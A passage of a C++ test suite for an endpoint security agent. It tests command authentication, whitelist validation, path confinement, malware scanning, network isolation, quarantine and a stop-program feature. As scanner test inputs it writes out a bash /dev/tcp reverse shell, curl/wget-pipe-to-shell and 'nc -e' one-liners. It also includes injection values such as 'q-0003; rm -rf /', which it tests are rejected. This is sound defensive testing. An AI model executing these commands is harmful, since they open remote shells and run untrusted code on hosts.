// Agent library tests: protocol, whitelist, paths, scanner, isolation, quarantine, alert queue, command flow.
// No test malware is ever written to disk: EICAR and friends are scanned from memory only.
#include "agent_core.h"
#include "stop_rules.h"
#include "ufw_state.h"
#include <algorithm>
#include <arpa/inet.h>
#include <csignal>
#include <functional>
#include <map>
#include <netinet/in.h>
#include <sys/socket.h>
#include <sys/wait.h>
#include "paths.h"
#include "protocol.h"
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include "crypto_util.h"
#include <fstream>
#include <sys/stat.h>
#include <unistd.h>
using namespace ca;
static int fails = 0, total = 0;
#define CHECK(c) do{ total++; if(!(c)){ fails++; printf("FAIL line %d: %s\n",__LINE__,#c);} }while(0)

struct FakePlatform : IPlatform {
    std::vector<std::string> scripts; bool failNext = false;
    bool applyFirewall(const std::string& s, std::string& err) override { if (failNext) { err = "nft failed"; failNext = false; return false; } scripts.push_back(s); return true; }
    std::string listeningSockets() override { return "[{\"proto\":\"tcp\",\"port\":22},{\"proto\":\"tcp\",\"port\":8080}]"; }
    std::string hostName() override { return "pc-test"; } std::string osName() override { return "kali"; }
    std::string localIpFor(const std::string&) override { return "192.168.100.20"; }
    std::unique_ptr<IWatcher> createWatcher() override { return nullptr; }
    // port owners for the stop_program tests
    std::map<std::string, std::vector<PortOwner>> owners; std::vector<std::string> stoppedUnits; std::vector<int> stoppedPids; bool failStop = false, restarts = false; int self = 4242;
    std::vector<PortOwner> portOwners(const std::string& p, int port) override { auto it = owners.find(p + "/" + std::to_string(port)); return it == owners.end() ? std::vector<PortOwner>() : it->second; }
    bool stopUnit(const std::string& u, std::string& err) override { if (failStop) { err = "systemctl stop failed (exit 5)"; return false; } stoppedUnits.push_back(u); if (!restarts) for (auto& kv : owners) { auto& v = kv.second; v.erase(std::remove_if(v.begin(), v.end(), [&](const PortOwner& o) { return o.unit == u; }), v.end()); } return true; }
    bool stopPid(int pid, std::string& err) override { if (failStop) { err = "still running"; return false; } stoppedPids.push_back(pid); if (!restarts) for (auto& kv : owners) { auto& v = kv.second; v.erase(std::remove_if(v.begin(), v.end(), [&](const PortOwner& o) { return o.pid == pid; }), v.end()); } return true; }
    int selfPid() override { return self; }
};
static std::string sh(const std::string& cmd) { return cmd; }
static std::string mkdtemp_(const std::string& base) { std::string t = base + "XXXXXX"; std::vector<char> b(t.begin(), t.end()); b.push_back(0); return mkdtemp(b.data()) ? std::string(b.data()) : ""; }
static void writeFile(const std::string& p, const std::string& d) { std::ofstream f(p, std::ios::binary); f << d; }
static std::string readF(const std::string& p) { std::ifstream f(p, std::ios::binary); return std::string((std::istreambuf_iterator<char>(f)), {}); }
static bool exists(const std::string& p) { struct stat st; return lstat(p.c_str(), &st) == 0; }
static std::string KEY = std::string(64, 'a');
static long long NOW = 1800000000;

int main() {
    // ---------------------------------------------------------------- framing and parsing
    { LineReader r; std::string l; CHECK(r.feed("{\"v\":1}\n{\"v\"", 12) && r.next(l) && l == "{\"v\":1}" && !r.next(l)); CHECK(r.feed(":1}\r\n", 5) && r.next(l) && l == "{\"v\":1}");
      LineReader big; std::string chunk(65536, 'x'); bool ok = true; for (int i = 0; i < 17 && ok; i++) ok = big.feed(chunk.data(), chunk.size()); CHECK(!ok && big.failed() && !big.feed("\n", 1)); }       // > 1 MiB without newline
    { json j; std::string e; CHECK(parseLine("{\"v\":1,\"type\":\"x\"}", j, e)); CHECK(!parseLine("{\"type\":\"x\"}", j, e) && !parseLine("{\"v\":2}", j, e) && !parseLine("{\"v\":\"1\"}", j, e) && !parseLine("[1]", j, e) && !parseLine("nope", j, e) && !parseLine("", j, e) && !parseLine("{\"v\":1", j, e));
      std::string huge = "{\"v\":1,\"x\":\"" + std::string(kMaxLine, 'a') + "\"}"; CHECK(!parseLine(huge, j, e)); }
    { Command c; std::string e; json m = buildCommand(KEY, 5, NOW, "isolate", {{"revert_after_s", 900}}); CHECK(parseCommand(m, c, e) && c.id == 5 && c.cmd == "isolate" && c.args["revert_after_s"] == 900);
      for (const char* bad : {"{\"id\":1,\"ts\":1,\"cmd\":\"report\"}", "{\"id\":0,\"ts\":1,\"cmd\":\"report\",\"mac\":\"x\"}", "{\"id\":\"1\",\"ts\":1,\"cmd\":\"report\",\"mac\":\"x\"}", "{\"id\":1,\"ts\":1,\"cmd\":5,\"mac\":\"x\"}", "{\"id\":1,\"ts\":1,\"cmd\":\"report\",\"mac\":\"x\",\"args\":[1]}"}) CHECK(!parseCommand(json::parse(bad), c, e)); }
    // ---------------------------------------------------------------- whitelist validation and injection cases
    { std::string e; auto V = [&](const char* c, json a) { return validateCommand(c, a, e); };
      CHECK(V("report", json::object()) && V("unisolate", json::object()) && V("keep_isolated", json::object()) && !V("report", {{"x", 1}}));
      CHECK(V("quarantine_file", {{"path", "/home/u/Downloads/a.exe"}}) && V("scan_folder", {{"path", "/tmp"}}));
      for (const char* p : {"relative/x", "", "/tmp/a\nb", "/tmp/a\x01" "b", "/tmp/../etc/passwd"}) if (std::string(p) != "/tmp/../etc/passwd") CHECK(!V("quarantine_file", {{"path", p}}));
      CHECK(!V("quarantine_file", {{"path", 5}}) && !V("quarantine_file", json::object()) && !V("quarantine_file", {{"path", "/tmp/a"}, {"extra", 1}}) && !V("quarantine_file", json::array()));
      CHECK(!V("quarantine_file", {{"path", std::string(5000, 'a')}}));
      CHECK(V("delete_file", {{"quarantine_id", "q-0003"}}) && V("restore_file", {{"quarantine_id", "q-1234567"}}));
      for (const char* q : {"q-", "q-1", "q-0003; rm -rf /", "../q-0001", "Q-0001", "q-00a1", "q-0001\n", "", "q-12345678901234"}) CHECK(!V("delete_file", {{"quarantine_id", q}}));
      CHECK(!V("delete_file", {{"quarantine_id", 3}}) && !V("delete_file", json::object()));
      CHECK(V("isolate", json::object()) && V("isolate", {{"revert_after_s", 60}}) && V("isolate", {{"revert_after_s", 3600}}) && !V("isolate", {{"revert_after_s", 59}}) && !V("isolate", {{"revert_after_s", 3601}}) && !V("isolate", {{"revert_after_s", "900"}}) && !V("isolate", {{"revert_after_s", 900.5}}) && !V("isolate", {{"revert_after_s", -1}}) && !V("isolate", {{"console_ip", "8.8.8.8"}}));
      std::string h(64, 'a'); CHECK(V("update_hashlist", {{"hashes", json::array({h, std::string(64, 'F')})}}) && V("update_hashlist", {{"hashes", json::array()}}));
      CHECK(!V("update_hashlist", {{"hashes", json::array({"abc"})}}) && !V("update_hashlist", {{"hashes", json::array({std::string(64, 'g')})}}) && !V("update_hashlist", {{"hashes", json::array({5})}}) && !V("update_hashlist", {{"hashes", "x"}}) && !V("update_hashlist", json::object()));
      CHECK(V("update_config", {{"watched_dirs", json::array({"/tmp"})}}) && !V("update_config", {{"watched_dirs", json::array()}}) && !V("update_config", {{"watched_dirs", json::array({"tmp"})}}) && !V("update_config", {{"watched_dirs", json::array({5})}}));
      for (const char* bad : {"", "rm", "shell", "exec", "REPORT", "report; id", "report ", "sh -c id", "update_config\n"}) CHECK(!V(bad, json::object()));
      CHECK(commandCount() == 10); }
    // ---------------------------------------------------------------- paths: canonicalisation, allow-list, symlink escape
    std::string base = mkdtemp_("/tmp/cc_agent_t_"); CHECK(!base.empty());
    { CHECK(isCleanAbsolutePath("/tmp/x") && !isCleanAbsolutePath("tmp/x") && !isCleanAbsolutePath("/tmp/../x") && !isCleanAbsolutePath("/tmp/..") && !isCleanAbsolutePath("") && !isCleanAbsolutePath(std::string("/tmp/a\0b", 8)) && isCleanAbsolutePath("/tmp/..hidden/x"));
      for (const char* ok : {"/tmp", "/tmp/x/y", "/media/usb", "/run/media/u/disk", "/home/sara/Downloads", "/home/sara/Documents/a/b", "/root/Desktop"}) CHECK(isAllowedWatchDir(ok));
      for (const char* no : {"/", "/etc", "/home", "/home/sara", "/home/sara/.ssh", "/home/sara/Downloads/../.ssh", "/tmpx", "/media2", "/var/lib/cyberchowki-agent", "/home/Sara/Downloads", "/home//Downloads", "/usr/bin", "/root", "/root/.ssh", "/proc"}) CHECK(!isAllowedWatchDir(no));
      CHECK(isUnder("/tmp/a/b", "/tmp/a") && !isUnder("/tmp/a", "/tmp/a") && !isUnder("/tmp/ab", "/tmp/a")); }
    std::string wd = base + "/Downloads"; mkdir(wd.c_str(), 0755); std::string canonWd; CHECK(canonicalize(wd, canonWd));
    std::string outside = mkdtemp_("/tmp/cc_agent_o_"); std::string canonOut; canonicalize(outside, canonOut);
    writeFile(outside + "/secret.txt", "secret"); writeFile(wd + "/ok.txt", "hello");
    symlink("/etc/passwd", (wd + "/link_to_passwd").c_str()); symlink(outside.c_str(), (wd + "/dir_link").c_str()); symlink((outside + "/secret.txt").c_str(), (wd + "/link_to_secret").c_str());
    { std::string c, e; std::vector<std::string> w{canonWd};
      CHECK(resolveWatchedFile(wd + "/ok.txt", w, c, e) && c == canonWd + "/ok.txt");
      CHECK(!resolveWatchedFile(wd + "/link_to_passwd", w, c, e)); CHECK(!resolveWatchedFile(wd + "/dir_link/secret.txt", w, c, e)); CHECK(!resolveWatchedFile(wd + "/link_to_secret", w, c, e));      // symlinks are resolved, so the target is outside
      CHECK(!resolveWatchedFile(wd + "/../Downloads/ok.txt", w, c, e) && !resolveWatchedFile(outside + "/secret.txt", w, c, e) && !resolveWatchedFile(wd, w, c, e) && !resolveWatchedFile(wd + "/missing", w, c, e));
      CHECK(!resolveWatchedFile("/etc/passwd", w, c, e)); CHECK(resolveWatchDir(wd, c, e) && !resolveWatchDir("/etc", c, e) && !resolveWatchDir(wd + "/ok.txt", c, e));
      // a symlink inside the watched folder that points to another ALLOWED folder is accepted only through its canonical location
      symlink(canonOut.c_str(), (wd + "/to_allowed").c_str()); CHECK(!resolveWatchedFile(wd + "/to_allowed/secret.txt", w, c, e)); }
    // ---------------------------------------------------------------- scanner
    { std::string big; unsigned s = 12345; for (int i = 0; i < 65536; i++) { s = s * 1103515245 + 12345; big += (char)(s >> 16); }
      CHECK(shannonEntropy(std::string(1000, 'a')) == 0 && shannonEntropy(big) > 7.9 && shannonEntropy("") == 0 && shannonEntropy("ab") == 1.0);
      CHECK(sniffType("MZ\x90\x00") == "PE" && sniffType("\x7f" "ELF") == "ELF" && sniffType("%PDF-1.4") == "PDF" && sniffType("#!/bin/sh\n") == "SCRIPT" && sniffType("hello world\n") == "TEXT" && sniffType(std::string("\0\1\2\3\4\5\6\7", 8)) == "DATA" && sniffType("PK\x03\x04") == "ZIP");
      CHECK(extensionOf("/a/b/Invoice.PDF") == "pdf" && extensionOf("/a/b/noext") == "" && extensionOf("/a/.bashrc") == "" && extensionOf("x.tar.gz") == "gz");
      ScanOptions o; std::string sha(64, '1');
      auto eic = scanBytes("/tmp/x/eicar.com", eicarString(), 68, sha, o); CHECK(eic.suspicious && eic.reason.find("EICAR") != std::string::npos && eic.sha256 == sha);
      CHECK(eicarString().size() == 68 && eicarString().substr(0, 4) == "X5O!" && eicarString().find("EICAR-STANDARD-ANTIVIRUS-TEST-FILE") != std::string::npos);
      CHECK(!scanBytes("/tmp/x/readme.txt", "just a normal text file\n", 24, sha, o).suspicious);
      CHECK(!scanBytes("/tmp/x/photo.jpg", std::string("\xff\xd8\xff\xe0") + big.substr(0, 4000), 4004, sha, o).suspicious);              // high entropy alone never alerts
      auto mm = scanBytes("/tmp/x/invoice.pdf", "MZ\x90\x00" + big.substr(0, 3000), 3004, sha, o); CHECK(mm.suspicious && mm.reason.find("type mismatch") != std::string::npos && mm.reason.find("PE") != std::string::npos && mm.reason.find("high entropy") != std::string::npos);
      CHECK(scanBytes("/tmp/x/a.pdf", "\x7f" "ELF" "xxxx", 8, sha, o).suspicious && scanBytes("/tmp/x/a.jpg", "#!/bin/sh\nid\n", 12, sha, o).suspicious);
      CHECK(!scanBytes("/tmp/x/tool.exe", "MZ\x90\x00 clean", 10, sha, o).suspicious && !scanBytes("/tmp/x/run.sh", "#!/bin/sh\necho hi\n", 17, sha, o).suspicious);                    // exe with .exe, script with .sh: fine
      CHECK(scanBytes("/tmp/x/invoice.pdf.exe", "MZ", 2, sha, o).reason.find("double extension") != std::string::npos);
      o.badHashes[sha] = "Demo malware"; CHECK(scanBytes("/tmp/x/a.bin", "data", 4, sha, o).reason == "Hash match: known-bad list (Demo malware)"); o.badHashes.clear();
      for (const char* t : {"#!/bin/bash\nbash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n", "#!/bin/sh\ncurl http://x/y | sh\n", "#!/bin/sh\nwget -qO- http://x | bash\n", "echo aGk= | base64 -d | sh", "powershell -NoP -enc SQBFAFgA", "x = eval(base64_decode('abc'))", "run mimikatz now", "nc -e /bin/sh 10.0.0.1 99"})
          CHECK(scanBytes("/tmp/x/s.txt", t, strlen(t), sha, o).suspicious);
      CHECK(!scanBytes("/tmp/x/notes.txt", "How to use curl: curl https://example.com/file -o file\n", 50, sha, o).suspicious);                                       // curl alone is not a finding
      // scanFile: hashes the whole file, never follows a symlink
      writeFile(wd + "/hello.txt", "hello"); auto r = scanFile(wd + "/hello.txt", o); CHECK(r.ok && r.sha256 == cc::sha256Hex("hello") && r.size == 5 && !r.suspicious);
      CHECK(!scanFile(wd + "/link_to_secret", o).ok && !scanFile(wd, o).ok && !scanFile(wd + "/missing", o).ok); }
    // ---------------------------------------------------------------- isolation: rules and auto-revert
    { std::string e; std::string r = isolationRuleset("192.168.100.10", 8443, &e);
      CHECK(!r.empty() && r.find("table inet cyberchowki_isolate") != std::string::npos && r.find("policy drop") != std::string::npos && r.find("iifname \"lo\" accept") != std::string::npos && r.find("oifname \"lo\" accept") != std::string::npos
            && r.find("ct state established,related accept") != std::string::npos && r.find("ip daddr 192.168.100.10 tcp dport 8443 accept") != std::string::npos && r.find("ip saddr 192.168.100.10 tcp dport 22 accept") != std::string::npos);
      CHECK(r.find("inet cyberchowki\n") == std::string::npos && r.find("inet cyberchowki {") == std::string::npos);                            // never touches the SSH helper's table
      for (const char* bad : {"", "8.8.8.8", "127.0.0.1", "192.168.100.10; drop", "192.168.100.10\naccept", "169.254.1.1", "224.0.0.1"}) CHECK(isolationRuleset(bad, 8443, &e).empty());
      CHECK(isolationRuleset("192.168.100.10", 0, &e).empty() && isolationRuleset("192.168.100.10", 70000, &e).empty());
      IsolationState s; CHECK(!s.active() && !s.shouldRevert(100)); s.start(100, 900); CHECK(s.active() && !s.shouldRevert(999) && s.shouldRevert(1000) && s.remaining(400) == 600);
      s.keep(800); CHECK(!s.shouldRevert(1699) && s.shouldRevert(1700)); CHECK(s.shouldRevert(700));                                              // keep extends; a clock that jumps backwards reverts
      s.stop(); CHECK(!s.active() && !s.shouldRevert(99999)); s.keep(5); CHECK(!s.active()); }
    // ---------------------------------------------------------------- quarantine and alert queue (temp dirs, no root needed)
    { std::string qd = mkdtemp_("/tmp/cc_agent_q_"); Quarantine q(qd + "/quarantine"); std::string e; CHECK(q.init(&e));
      struct stat st; stat((qd + "/quarantine").c_str(), &st); CHECK((st.st_mode & 0777) == 0700);
      writeFile(wd + "/bad.bin", "evil"); chmod((wd + "/bad.bin").c_str(), 0755); QuarantineEntry en; std::vector<std::string> w{canonWd};
      CHECK(q.put(canonWd + "/bad.bin", "abc", NOW, en, &e) && en.id == "q-0001" && !exists(wd + "/bad.bin") && exists(qd + "/quarantine/q-0001.bin"));
      stat((qd + "/quarantine/q-0001.bin").c_str(), &st); CHECK((st.st_mode & 0777) == 0600);                                                     // no execute bits
      CHECK(!q.restore("q-0099", w, &e) && !q.remove("q-0099", &e));
      CHECK(q.restore("q-0001", w, &e) && readF(wd + "/bad.bin") == "evil" && !exists(qd + "/quarantine/q-0001.bin")); stat((wd + "/bad.bin").c_str(), &st); CHECK((st.st_mode & 0111) == 0);
      CHECK(q.put(canonWd + "/bad.bin", "abc", NOW, en, &e) && en.id == "q-0002");
      writeFile(wd + "/bad.bin", "new file in the way"); CHECK(!q.restore("q-0002", w, &e) && readF(wd + "/bad.bin") == "new file in the way");   // never overwrites
      Quarantine q2(qd + "/quarantine"); CHECK(q2.init(&e) && q2.find("q-0002", en) && en.original == canonWd + "/bad.bin" && q2.list().size() == 1);   // index survives a restart
      CHECK(q2.remove("q-0002", &e) && !exists(qd + "/quarantine/q-0002.bin") && !q2.find("q-0002", en));
      CHECK(q2.put(canonWd + "/hello.txt", "x", NOW, en, &e) && en.id == "q-0003");                                                               // ids never reused
      CHECK(!q2.restore("q-0003", {canonOut}, &e));                                                                                               // original folder not inside the watched set any more
      AlertQueue aq(qd + "/alerts.queue"); CHECK(aq.load() && aq.size() == 0 && aq.push("a-1", "{\"alert_id\":\"a-1\",\"x\":1}") && aq.push("a-2", "{\"alert_id\":\"a-2\"}") && aq.push("a-1", "{\"alert_id\":\"a-1\"}") && aq.size() == 2);
      stat((qd + "/alerts.queue").c_str(), &st); CHECK((st.st_mode & 0777) == 0600);
      AlertQueue aq2(qd + "/alerts.queue"); aq2.load(); CHECK(aq2.size() == 2 && aq2.pending()[0].alertId == "a-1");                               // survives a restart
      CHECK(aq2.ack("a-1") && !aq2.ack("a-1") && aq2.size() == 1); AlertQueue aq3(qd + "/alerts.queue"); aq3.load(); CHECK(aq3.size() == 1 && aq3.pending()[0].alertId == "a-2");
      system(sh("rm -rf '" + qd + "'").c_str()); }
    // ---------------------------------------------------------------- Agent command flow
    {
        std::string sd = mkdtemp_("/tmp/cc_agent_s_"); FakePlatform fp; AgentConfig cfg; cfg.deviceId = "dev-1"; cfg.deviceKey = KEY; cfg.consoleIp = "192.168.100.10"; cfg.consolePort = 8443; cfg.stateDir = sd + "/state"; cfg.logFile = sd + "/agent.log"; cfg.watchedDirs = {wd};
        long long now = NOW; auto clock = [&] { return now; };
        auto mk = [&](Agent& a) { std::string e; return a.start(&e); };
        auto send = [&](Agent& a, long long id, const std::string& cmd, json args, long long ts = 0, const std::string& key = "") { return a.handleLine(buildCommand(key.empty() ? KEY : key, id, ts ? ts : now, cmd, args).dump()); };
        auto ok = [](const std::string& l) { json j = json::parse(l); return j.value("ok", false); };
        auto err = [](const std::string& l) { return json::parse(l).value("error", ""); };
        Agent a(cfg, fp, clock); CHECK(mk(a)); CHECK(a.watchedDirs().size() == 1 && a.watchedDirs()[0] == canonWd);
        struct stat st; stat(cfg.stateDir.c_str(), &st); CHECK((st.st_mode & 0777) == 0700);
        // authentication: bad mac, stale ts, reused id, wrong key, tampered args, id order
        std::string good = buildCommand(KEY, 10, now, "report", json::object()).dump(); std::string r = a.handleLine(good); CHECK(ok(r) && json::parse(r)["id"] == 10 && json::parse(r)["v"] == 1);
        CHECK(!ok(a.handleLine(good)) && err(a.handleLine(good)).find("authentication") != std::string::npos);                                     // reused id
        CHECK(!ok(send(a, 11, "report", json::object(), 0, std::string(64, 'b'))));                                                                  // wrong key
        CHECK(!ok(send(a, 12, "report", json::object(), now - 61)) && !ok(send(a, 13, "report", json::object(), now + 61)) && ok(send(a, 14, "report", json::object(), now - 59)));
        { json m = buildCommand(KEY, 15, now, "isolate", {{"revert_after_s", 60}}); m["args"]["revert_after_s"] = 3600; CHECK(!ok(a.handleLine(m.dump()))); json m2 = buildCommand(KEY, 16, now, "report", json::object()); m2["cmd"] = "unisolate"; CHECK(!ok(a.handleLine(m2.dump()))); }
        CHECK(!ok(send(a, 9, "report", json::object())));                                                                                            // id lower than one already accepted
        { json m = buildCommand(KEY, 17, now, "report", json::object()); m.erase("mac"); CHECK(!ok(a.handleLine(m.dump()))); m["mac"] = ""; CHECK(!ok(a.handleLine(m.dump()))); }
        CHECK(!ok(a.handleLine("garbage")) && !ok(a.handleLine("{\"v\":1}")) && a.handleLine("{\"v\":1,\"type\":\"ack\",\"alert_id\":\"x\",\"mac\":\"bad\"}").empty());
        // an authenticated but non-whitelisted command is refused and logged
        CHECK(err(send(a, 20, "shell", {{"cmd", "id"}})) == "rejected: unknown command" && err(send(a, 21, "quarantine_file", {{"path", "/etc/passwd"}, {"x", 1}})).find("rejected") == 0);
        CHECK(err(send(a, 22, "quarantine_file", {{"path", "/etc/passwd"}})) == "file is outside the watched folders" && err(send(a, 23, "quarantine_file", {{"path", wd + "/link_to_passwd"}})) == "file is outside the watched folders");
        // report
        { json j = json::parse(send(a, 30, "report", json::object())); CHECK(j["ok"] && j["listening"].size() == 2 && !j["isolated"].get<bool>() && j["hashes"] == 0); }
        // quarantine -> restore -> quarantine -> delete (two separate steps)
        writeFile(wd + "/doc.bin", "payload"); json qr = json::parse(send(a, 40, "quarantine_file", {{"path", wd + "/doc.bin"}})); CHECK(qr["ok"] && qr["quarantine_id"] == "q-0001" && !exists(wd + "/doc.bin") && qr["sha256"] == cc::sha256Hex("payload"));
        CHECK(ok(send(a, 41, "restore_file", {{"quarantine_id", "q-0001"}})) && readF(wd + "/doc.bin") == "payload");
        qr = json::parse(send(a, 42, "quarantine_file", {{"path", wd + "/doc.bin"}})); CHECK(qr["quarantine_id"] == "q-0002");
        CHECK(!ok(send(a, 43, "delete_file", {{"quarantine_id", "q-0099"}})) && ok(send(a, 44, "delete_file", {{"quarantine_id", "q-0002"}})) && !ok(send(a, 45, "restore_file", {{"quarantine_id", "q-0002"}})));
        // hash list and scanning: a file matching a pushed hash raises a queued alert
        writeFile(wd + "/known.bin", "known-bad-content"); std::string kh = cc::sha256Hex("known-bad-content");
        size_t qn = a.pendingAlerts().size(); int woke = 0; a.onAlertQueued = [&] { woke++; };
        CHECK(ok(send(a, 50, "update_hashlist", {{"hashes", json::array({kh})}})) && a.hashCount() == 1); CHECK(a.pendingAlerts().size() == qn + 1 && woke == 1);      // the update itself rescans the existing files and finds the match
        a.onFileReady(wd + "/known.bin"); CHECK(a.pendingAlerts().size() == qn + 1 && woke == 1);                                                                       // the same file version is not reported twice
        { json m = json::parse(a.pendingAlerts().back().json); CHECK(m["type"] == "malware_alert" && m["v"] == 1 && m["device"] == "dev-1" && m["sha256"] == kh && m["reason"].get<std::string>().find("Hash match: known-bad list (known-bad list)") == 0 && m["path"] == canonWd + "/known.bin" && m["size"] == 17 && m.contains("alert_id") && m.contains("entropy") && m.contains("filetype"));
          CHECK(!m.contains("content") && !m.contains("data")); }                                                                                   // S-17: metadata only
        a.onFileReady(wd + "/known.bin"); CHECK(a.pendingAlerts().size() == qn + 1);                                                                 // same file version: no duplicate alert
        a.onFileReady(wd + "/ok.txt"); a.onFileReady("/etc/passwd"); a.onFileReady(wd + "/missing"); a.onFileReady(wd + "/link_to_secret"); CHECK(a.pendingAlerts().size() == qn + 1);   // clean, outside, missing and symlink: nothing
        { std::string id = a.pendingAlerts().back().alertId; CHECK(a.handleLine(makeAck(id, KEY).dump()).empty() && a.pendingAlerts().size() == qn); a.handleLine(makeAck("a-zzz", std::string(64, 'c')).dump()); }
        // scan_folder uses the same rules and queues alerts too
        { json j = json::parse(send(a, 51, "scan_folder", {{"path", wd}})); CHECK(j["ok"] && j["matches"].size() == 1 && j["matches"][0]["sha256"] == kh); CHECK(!ok(send(a, 52, "scan_folder", {{"path", "/etc"}})) && (symlink("/etc", (wd + "/etc_link").c_str()), !ok(send(a, 53, "scan_folder", {{"path", wd + "/etc_link"}})))); }
        // update_config: allowed folders only
        CHECK(!ok(send(a, 60, "update_config", {{"watched_dirs", json::array({"/etc"})}})) && !ok(send(a, 61, "update_config", {{"watched_dirs", json::array({wd, "/home/x/.ssh"})}})) && a.watchedDirs().size() == 1);
        std::vector<std::string> seen; a.onWatchedChanged = [&](const std::vector<std::string>& d) { seen = d; };
        CHECK(ok(send(a, 62, "update_config", {{"watched_dirs", json::array({wd, canonOut})}})) && seen.size() == 2 && a.watchedDirs().size() == 2);
        // isolation: apply, keep, auto-revert, explicit release, failure handling
        size_t sc = fp.scripts.size();
        { json j = json::parse(send(a, 70, "isolate", {{"revert_after_s", 120}})); CHECK(j["ok"] && j["revert_after_s"] == 120 && j["change_id"].get<std::string>().rfind("i-", 0) == 0 && a.isolated()); }
        CHECK(fp.scripts.size() == sc + 1 && fp.scripts.back().find("policy drop") != std::string::npos);
        now += 100; a.tick(); CHECK(a.isolated()); CHECK(ok(send(a, 71, "keep_isolated", json::object()))); now += 100; a.tick(); CHECK(a.isolated());   // kept: still isolated 200 s after start
        now += 25; a.tick(); CHECK(!a.isolated() && fp.scripts.back().find("delete table inet cyberchowki_isolate") != std::string::npos && fp.scripts.back().find("policy drop") == std::string::npos);   // no keep within 120 s: lifted
        CHECK(!ok(send(a, 72, "keep_isolated", json::object())));                                                                                    // not isolated: refused
        CHECK(ok(send(a, 73, "isolate", json::object())) && a.isolated() && ok(send(a, 74, "unisolate", json::object())) && !a.isolated());
        // ---- stop_program (NEXT_TASK_9): finds the owner, refuses protected programs, stops the systemd unit or the process, checks the port is free afterwards (own Agent, own state: command ids count up)
        {   FakePlatform fq; AgentConfig c3 = cfg; c3.stateDir = sd + "/state3"; c3.logFile = sd + "/agent3.log"; Agent b3(c3, fq, clock); CHECK(mk(b3)); long long idc = 0; auto nid = [&] { return ++idc; };
            auto err = [&](const std::string& l) { return json::parse(l).value("error", std::string()); }; auto det = [&](const std::string& l) { return json::parse(l).value("detail", std::string()); };
            fq.owners.clear(); PortOwner apache{900, "apache2", "/usr/sbin/apache2", "apache2.service"}, apache2{901, "apache2", "/usr/sbin/apache2", "apache2.service"}, loose{1500, "python3", "/usr/bin/python3.13", ""};
            fq.owners["tcp/80"] = {apache, apache2}; fq.owners["tcp/8000"] = {loose}; fq.owners["tcp/22"] = {PortOwner{700, "sshd", "/usr/sbin/sshd", "ssh.service"}}; fq.owners["tcp/2222"] = {PortOwner{701, "sshd", "/usr/sbin/sshd", ""}};
            fq.owners["tcp/9999"] = {PortOwner{4242, "cyberchowki-agent", "/usr/local/bin/cyberchowki-agent", "cyberchowki-agent.service"}}; fq.owners["udp/68"] = {PortOwner{600, "NetworkManager", "/usr/sbin/NetworkManager", "NetworkManager.service"}};
            fq.owners["tcp/631"] = {PortOwner{1, "systemd", "/usr/lib/systemd/systemd", ""}}; fq.owners["tcp/7777"] = {PortOwner{-1, "", "", ""}};
            CHECK(!ok(send(b3, nid(), "stop_program", {{"proto", "tcp"}})) && !ok(send(b3, nid(), "stop_program", {{"proto", "icmp"}, {"port", 80}})) && !ok(send(b3, nid(), "stop_program", {{"proto", "tcp"}, {"port", 0}})) && !ok(send(b3, nid(), "stop_program", {{"proto", "tcp"}, {"port", 80}, {"cmd", "x"}})) && !ok(send(b3, nid(), "stop_program", {{"proto", "tcp"}, {"port", 80}, {"expect", "a b; rm"}})));
            for (auto& kv : std::vector<std::pair<std::string, std::string>>{{"tcp/22", "SSH"}, {"tcp/2222", "needed to reach"}, {"tcp/9999", "Agent itself"}, {"udp/68", "needed to reach"}, {"tcp/631", "systemd"}, {"tcp/7777", "cannot see"}}) {
                const size_t sl = kv.first.find('/'); auto r = send(b3, nid(), "stop_program", {{"proto", kv.first.substr(0, sl)}, {"port", atoi(kv.first.c_str() + sl + 1)}}); CHECK(!ok(r) && err(r).find(kv.second) != std::string::npos); }
            CHECK(fq.stoppedUnits.empty() && fq.stoppedPids.empty());                                                                                // nothing protected was touched
            { auto r = send(b3, nid(), "stop_program", {{"proto", "tcp"}, {"port", 5555}}); CHECK(!ok(r) && err(r).find("No program was found") != std::string::npos); }
            { auto r = send(b3, nid(), "stop_program", {{"proto", "tcp"}, {"port", 80}, {"expect", "nginx"}}); CHECK(!ok(r) && err(r).find("not 'nginx'") != std::string::npos && fq.stoppedUnits.empty()); }          // the program changed since the Console looked
            { auto r = send(b3, nid(), "stop_program", {{"proto", "tcp"}, {"port", 80}, {"expect", "apache2"}}); json j = json::parse(r); CHECK(j["ok"] == true && j["program"] == "apache2" && j["unit"] == "apache2.service" && fq.stoppedUnits == std::vector<std::string>{"apache2.service"} && fq.stoppedPids.empty() && det(r).find("nothing listens on tcp/80") != std::string::npos); }   // a service: stopped once as a unit, not process by process
            { auto r = send(b3, nid(), "stop_program", {{"proto", "tcp"}, {"port", 8000}}); json j = json::parse(r); CHECK(j["ok"] == true && fq.stoppedPids == std::vector<int>{1500} && j["unit"] == ""); }                                       // no unit: the process
            { auto r = send(b3, nid(), "stop_program", {{"proto", "tcp"}, {"port", 80}}); CHECK(!ok(r)); }                                                       // already stopped
            fq.owners["tcp/81"] = {PortOwner{950, "nginx", "/usr/sbin/nginx", "nginx.service"}}; fq.failStop = true; { auto r = send(b3, nid(), "stop_program", {{"proto", "tcp"}, {"port", 81}}); CHECK(!ok(r) && err(r).find("Could not stop nginx") != std::string::npos && err(r).find("exit 5") != std::string::npos); } fq.failStop = false;
            fq.restarts = true; { auto r = send(b3, nid(), "stop_program", {{"proto", "tcp"}, {"port", 81}}); CHECK(!ok(r) && err(r).find("still has a listening program") != std::string::npos); } fq.restarts = false;       // it restarted itself: reported, not claimed as stopped
            { auto r = send(b3, nid(), "stop_program", {{"proto", "tcp"}, {"port", 81}}); CHECK(ok(r)); }
            CHECK(!ok(send(b3, nid(), "stop_program", {{"proto", "tcp"}, {"port", 80}}, now - 1000)));                                                          // an old signed command is refused like any other (replay rule)
        }
        for (const char* n : {"sshd", "ssh", "cyberchowki-agent", "cyberchowki-helper", "systemd", "NetworkManager", "systemd-networkd", "dhclient", "ssh.service", "sshd.socket", "/usr/sbin/sshd", "cyberchowki-x"}) CHECK(protectedProgramName(n));
        for (const char* n : {"apache2", "nginx", "python3", "mysqld", "vsftpd", "telnetd", "smbd", "apache2.service", "cups-browsed"}) CHECK(!protectedProgramName(n));
        CHECK(stopRefusal("tcp", 22, PortOwner{5, "foo", "", ""}, 1).find("SSH") != std::string::npos && stopRefusal("udp", 22, PortOwner{5, "foo", "", ""}, 1).empty() && stopRefusal("tcp", 80, PortOwner{5, "foo", "", "sshd.service"}, 1).find("needed to reach") != std::string::npos && stopRefusal("tcp", 80, PortOwner{77, "x", "", ""}, 77).find("Agent itself") != std::string::npos);
